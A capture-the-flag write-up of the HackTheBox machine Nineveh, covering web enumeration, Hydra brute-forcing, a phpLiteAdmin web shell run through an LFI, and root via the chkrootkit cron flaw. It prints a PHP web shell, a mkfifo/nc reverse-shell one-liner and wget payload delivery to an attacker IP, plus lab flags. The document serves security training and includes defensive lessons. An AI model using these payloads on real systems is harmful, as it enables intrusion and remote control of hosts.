# 🏛️ Nineveh — HackTheBox Writeup

> **Platform:** HackTheBox
> **Difficulty:** Medium
> **OS:** Linux (Ubuntu)
> **Author:** [Tanvir Ahmed](https://github.com/Tanvir-2) | [Portfolio](https://tanvirkarim.it)
> **Status:** ✅ Completed
> **Tags:** `Web` `gobuster` `Hydra` `phpLiteAdmin` `CVE-2015-6960` `LFI` `RCE` `chkrootkit` `CVE-2014-0476` `Privilege Escalation`

---

## 📋 Table of Contents

1. [Lab Overview](#lab-overview)
2. [Reconnaissance](#reconnaissance)
3. [Web Enumeration (HTTP & HTTPS)](#web-enumeration-http--https)
4. [Credential Brute-Forcing](#credential-brute-forcing)
5. [phpLiteAdmin RCE + LFI](#phplitadmin-rce--lfi)
6. [Initial Access](#initial-access)
7. [Privilege Escalation — chkrootkit Cron (CVE-2014-0476)](#privilege-escalation--chkrootkit-cron-cve-2014-0476)
8. [Flags](#flags)
9. [Attack Chain](#-attack-chain)
10. [Skills Demonstrated](#-skills-demonstrated)
11. [Lessons Learned](#-lessons-learned)
12. [References](#references)
13. [Tools Used](#tools-used)

---

## 🏛️ Lab Overview

| Field | Details |
|-------|---------|
| **Target IP** | `10.129.156.78` |
| **Hostname** | `nineveh.htb` |
| **OS** | Ubuntu Linux (Apache 2.4.18) |
| **Difficulty** | Medium |
| **Focus Areas** | Web enumeration, credential brute-forcing, phpLiteAdmin RCE, LFI, cron-based privilege escalation |

**Lab Summary:**
Nineveh is a Medium Linux box with two web servers (HTTP and HTTPS). Directory brute-forcing exposes a department login portal and a phpLiteAdmin instance, both cracked with Hydra. phpLiteAdmin **1.9** (CVE-2015-6960) allows a PHP payload to be written into a SQLite database file, which is then executed through a **Local File Inclusion** in `manage.php` — yielding a `www-data` shell. A root-run **chkrootkit** cron job (CVE-2014-0476) executes an attacker-controlled `/tmp/update` file, escalating to **root**.

---

## 🔍 Reconnaissance

### Port Scan

```bash
nmap -sV -sS -sC -A -T5 -p- -Pn 10.129.156.78
```

<img width="1754" height="687" alt="image" src="https://github.com/user-attachments/assets/5d948e92-ef3d-4073-9858-473c57c4f52e" />


### Results

| Port | Service | Version/Details |
|------|---------|-----------------|
| 80/tcp | http | Apache httpd 2.4.18 (Ubuntu) — no title |
| 443/tcp | https | Apache httpd 2.4.18 (Ubuntu) — SSL cert CN `nineveh.htb` |

Both ports run Apache; the SSL certificate confirms the hostname `nineveh.htb`.

---

## 🌐 Web Enumeration (HTTP & HTTPS)

### Port 80

```bash
gobuster dir --url http://10.129.156.78 \
  -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 30 -k
```

<img width="1025" height="497" alt="image" src="https://github.com/user-attachments/assets/b5b4f81c-1c9e-43b8-b781-7b0388a13b2f" />


```
/department   (Status: 301)
/server-status (Status: 403)
```

### Port 443

```bash
gobuster dir --url https://10.129.156.78 \
  -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 30 -k
```

<img width="982" height="445" alt="image" src="https://github.com/user-attachments/assets/b44bbf1b-1178-4ad4-8e62-68c2776c808f" />


```
/db           (Status: 301)   -> phpLiteAdmin
/secure_notes (Status: 301)
/server-status (Status: 403)
```

**Two login surfaces discovered:** `/department/login.php` (HTTP) and `/db/` (phpLiteAdmin, HTTPS).

---

## 🔑 Credential Brute-Forcing

### Department Login (Port 80)

```bash
hydra -l admin -P /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt 10.129.156.78 \
  http-post-form "/department/login.php:username=^USER^&password=^PASS^:Invalid"
```

<img width="1492" height="243" alt="image" src="https://github.com/user-attachments/assets/7b6ac5d8-c592-46dd-aaf6-9eb6a4913f8b" />


```
admin : 1q2w3e4r5t
```

Logging in reveals an internal note hinting at a **"secret folder"**, the username **amrois**, and a reminder that the db interface needs improving.

### phpLiteAdmin Login (Port 443)

```bash
hydra -l '' -P /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt 10.129.156.78 \
  https-post-form "/db/index.php:password=^PASS^&remember=yes&login=Log+In&proc_login=true:Incorrect password"
```

<img width="1548" height="243" alt="image" src="https://github.com/user-attachments/assets/fd793bf0-5d77-49da-8b70-9495d389a6bb" />


```
phpLiteAdmin password : password123
```

> **🎯 Finding:** `/db/` is **phpLiteAdmin v1.9** — a version vulnerable to CVE-2015-6960 (remote code execution via a crafted SQLite database).

---

## 💥 phpLiteAdmin RCE + LFI

**CVE-2015-6960** lets an authenticated phpLiteAdmin user create a SQLite database with a `.php` extension and store PHP code inside a text field. Paired with the Local File Inclusion in `/department/manage.php`, the planted PHP is executed.

### Step 1 — Create a PHP-backed database

In phpLiteAdmin, create a new database named `hack.php`, then create a table with a text field whose default value is a web shell:

```php
<?php system($_GET['cmd']); ?>
```

<img width="729" height="180" alt="image" src="https://github.com/user-attachments/assets/77fd63ea-7fc8-44ea-ba1f-22f9b1900e5a" />
<img width="903" height="254" alt="image" src="https://github.com/user-attachments/assets/289b2a45-2a80-4094-bbad-d2f04ea349ce" />



Rename the database so it lands in a predictable, includable path:

```
/var/tmp/ninevehNotes.php
```

<img width="903" height="254" alt="image" src="https://github.com/user-attachments/assets/78a2c79b-5bba-469c-a65c-8b298744b71d" />


### Step 2 — Trigger via the manage.php LFI

The `notes` parameter of `manage.php` includes arbitrary local files. Point it at the planted PHP database and pass commands via `cmd`:

```
http://10.129.156.78/department/manage.php?notes=/var/tmp/ninevehNotes.php&cmd=id
```

> **🎯 Finding:** A writable PHP file + an LFI sink = reliable remote code execution. phpLiteAdmin wrote the payload; `manage.php` executed it.

---

## 🚪 Initial Access

A reverse shell was triggered through the LFI and caught with Netcat:

```bash
rlwrap nc -lvnp 1234
```

<img width="1228" height="632" alt="image" src="https://github.com/user-attachments/assets/86d24b4f-7320-43cb-aa08-32b65466b48f" />


```
connect to [10.10.16.3] from (UNKNOWN) [10.129.156.78]
$ id    # uid=33(www-data)
```

Stabilise the shell:

```bash
python3 -c "import pty;pty.spawn('/bin/bash')"
```

The shell runs as **`www-data`** — `user.txt` in `/home/amrois` is not yet readable, so privilege escalation is required.

---

## 🔺 Privilege Escalation — chkrootkit Cron (CVE-2014-0476)

Enumeration reveals a `/report` directory filling with `report-<timestamp>.txt` files — the output of **chkrootkit** running on a schedule as **root**.

<img width="841" height="487" alt="image" src="https://github.com/user-attachments/assets/512619b6-9ba5-4792-a44b-446e67d3fd5b" />
<img width="670" height="299" alt="image" src="https://github.com/user-attachments/assets/ef1d1e55-bb87-4c87-b0b7-078839fd10c8" />
<img width="1041" height="282" alt="image" src="https://github.com/user-attachments/assets/0878646b-d158-455e-bb47-ae9167062193" />



**CVE-2014-0476:** chkrootkit executes a file named `update` in `/tmp` as the user running chkrootkit (root). Planting a malicious `/tmp/update` yields root on the next run.

> *Steps to reproduce (ExploitDB 33899): put an executable file named `update` with a non-root owner in `/tmp`, then wait for chkrootkit to run as uid 0.*

### Step 1 — Craft the `update` payload

```bash
# update
#!/bin/bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.16.3 8888 >/tmp/f
```

### Step 2 — Deliver it to /tmp

```bash
# attacker: serve the file
python3 -m http.server 8000

# target
cd /tmp
wget http://10.10.16.3:8000/update
chmod +x update
```

<img width="941" height="429" alt="image" src="https://github.com/user-attachments/assets/a1885ba8-6025-412f-803b-8eab6ab41922" />


### Step 3 — Catch the root shell

```bash
nc -lvnp 8888
```

When the chkrootkit cron fires, it executes `/tmp/update` as root:

<img width="767" height="460" alt="image" src="https://github.com/user-attachments/assets/e4a5afde-d8f7-4981-8c53-e5b8dd37e22d" />


```
connect to [10.10.16.3] from (UNKNOWN) [10.129.156.78]
# id
uid=0(root) gid=0(root) groups=0(root)
```

> **🏆 Root achieved** via the chkrootkit cron job.

---

## 🚩 Flags

With root, both flags are read:

```bash
# cat root.txt      (in root's directory)
# cat /home/amrois/user.txt
```

<img width="767" height="460" alt="image" src="https://github.com/user-attachments/assets/9f03237f-745a-40fb-8b43-8f4cc9d470f3" />


| Flag | Location | Value |
|------|----------|-------|
| **user.txt** | `/home/amrois/user.txt` | `d210665d3ac96ddbaaf1fffeeaf0ef46` |
| **root.txt** | `/root/root.txt` | `5694025267280c3c480dda82600cf8e9` |

---

## 🗺️ Attack Chain

```
┌─────────────────────────────────────────────────────────────────────────┐
│                       NINEVEH — ATTACK CHAIN                           │
└─────────────────────────────────────────────────────────────────────────┘

[Attacker 10.10.16.3]
        │
        │ 1. Nmap → 80 (Apache) + 443 (Apache SSL, nineveh.htb)
        ▼
[Web Enumeration]
        │
        │ 2. gobuster :80 → /department (login.php)
        │ 3. gobuster :443 → /db (phpLiteAdmin v1.9)
        ▼
[Credential Brute-Forcing]
        │
        │ 4. hydra department → admin : 1q2w3e4r5t
        │ 5. hydra phpLiteAdmin → password123
        ▼
[phpLiteAdmin RCE (CVE-2015-6960) + LFI]
        │
        │ 6. create DB hack.php w/ <?php system($_GET['cmd']);?>
        │ 7. rename to /var/tmp/ninevehNotes.php
        │ 8. manage.php?notes=/var/tmp/ninevehNotes.php&cmd=... → RCE
        ▼
[Initial Access — www-data]
        │
        │ 9. reverse shell → nc :1234 ; stabilise
        │ 10. user.txt not readable as www-data
        ▼
[Privesc — chkrootkit cron (CVE-2014-0476)]
        │
        │ 11. /report fills with chkrootkit output (root cron)  ⭐
        │ 12. plant /tmp/update (reverse shell) ; chmod +x
        │ 13. cron runs /tmp/update as root → nc :8888
        ▼
[Root]
        │
        │ 14. user.txt → d210665d3ac96ddbaaf1fffeeaf0ef46
        │ 15. root.txt → 5694025267280c3c480dda82600cf8e9
        ▼
[🏆 PWNED]
```

---

## 🛡️ Skills Demonstrated

| # | Skill | MITRE ATT&CK Technique | TTP ID |
|---|-------|------------------------|--------|
| 1 | Port scanning & service enumeration | Network Service Discovery | T1046 |
| 2 | Web directory brute-forcing (HTTP + HTTPS) | Active Scanning: Wordlist Scanning | T1595.003 |
| 3 | Login brute-forcing (Hydra) | Brute Force: Password Guessing | T1110.001 |
| 4 | CMS/app version fingerprinting | Software Discovery | T1518 |
| 5 | phpLiteAdmin RCE (CVE-2015-6960) | Exploit Public-Facing Application | T1190 |
| 6 | Local File Inclusion → code execution | Exploitation for Client Execution | T1203 |
| 7 | Web shell / reverse shell | Command and Scripting Interpreter: Unix Shell | T1059.004 |
| 8 | Scheduled-task (cron) abuse — chkrootkit | Scheduled Task/Job: Cron | T1053.003 |
| 9 | Ingress tool transfer | Ingress Tool Transfer | T1105 |

---

## 📚 Lessons Learned

### 🔴 Offensive Perspective

1. **Enumerate every web port separately.** HTTP and HTTPS served different content — the phpLiteAdmin instance only appeared on 443. Always fuzz each virtual host and scheme independently.

2. **Read the application for hints.** The department portal leaked the `amrois` username and a "secret folder" hint — context that guided the rest of the box.

3. **Version-match before brute-forcing exploits.** phpLiteAdmin **1.9** maps directly to CVE-2015-6960. Fingerprint first, then reach for the known technique.

4. **Chain a write primitive with an include sink.** phpLiteAdmin could write a `.php` file; `manage.php` could include it. Neither alone is RCE — together they are.

5. **Cron jobs are a top Linux privesc vector.** A root-run chkrootkit executing `/tmp/update` (CVE-2014-0476) turned a `www-data` shell into root with a single planted file. Always watch for periodically-changing files and root-owned schedulers.

### 🔵 Defensive Perspective

1. **Patch and remove outdated admin panels.** phpLiteAdmin 1.9 has public RCE; never expose it, and keep it current. Require strong, rate-limited authentication on all portals.

2. **Enforce strong credentials.** `1q2w3e4r5t` and `password123` fell to `rockyou.txt`. Enforce complexity, MFA, and lockout.

3. **Eliminate LFI sinks.** `manage.php` included user-controlled paths. Validate include parameters against an allow-list and disable remote/arbitrary includes.

4. **Patch chkrootkit (CVE-2014-0476).** Update to a fixed version and ensure scheduled security tooling cannot execute world-writable files from `/tmp`.

5. **Lock down /tmp and cron context.** Mount `/tmp` with `noexec` where feasible and audit what root-run cron jobs execute.

### 🟡 Key Takeaways

- **Two servers, two logins, two cracks** — thorough enumeration of both schemes was essential.
- **Write + include = RCE** — the phpLiteAdmin/LFI combination is a classic pairing.
- **Root cron jobs are gold** — chkrootkit's CVE-2014-0476 is a textbook `/tmp` execution flaw.
- **Version fingerprinting shortcuts the kill chain** — identifying 1.9 made the foothold trivial.

---

## 📎 References

| Resource | URL |
|----------|-----|
| CVE-2015-6960 — phpLiteAdmin RCE | https://www.exploit-db.com/exploits/24044 |
| CVE-2014-0476 — chkrootkit | https://www.exploit-db.com/exploits/33899 |
| Hydra | https://github.com/vanhauser-thc/thc-hydra |
| MITRE ATT&CK — Exploit Public-Facing Application | https://attack.mitre.org/techniques/T1190/ |
| MITRE ATT&CK — Scheduled Task/Job: Cron | https://attack.mitre.org/techniques/T1053/003/ |
| HackTheBox — Nineveh | https://www.hackthebox.com/ |

---

## 🧰 Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service enumeration |
| `gobuster` | Web directory brute-forcing (HTTP & HTTPS) |
| `hydra` | Brute-forcing the department and phpLiteAdmin logins |
| phpLiteAdmin | Writing the PHP payload into a SQLite database (CVE-2015-6960) |
| Browser / `curl` | Triggering the manage.php LFI |
| `rlwrap` / `nc` | Reverse-shell listeners |
| `python3 -m http.server` / `wget` | Delivering the chkrootkit `update` payload |

---

<div align="center">

**[⬅ Back to Portfolio](https://github.com/Tanvir-2) | [🌐 tanvirkarim.it](https://tanvirkarim.it)**

*Nineveh — HackTheBox | Medium | phpLiteAdmin RCE + LFI → chkrootkit Cron → Root*

</div>
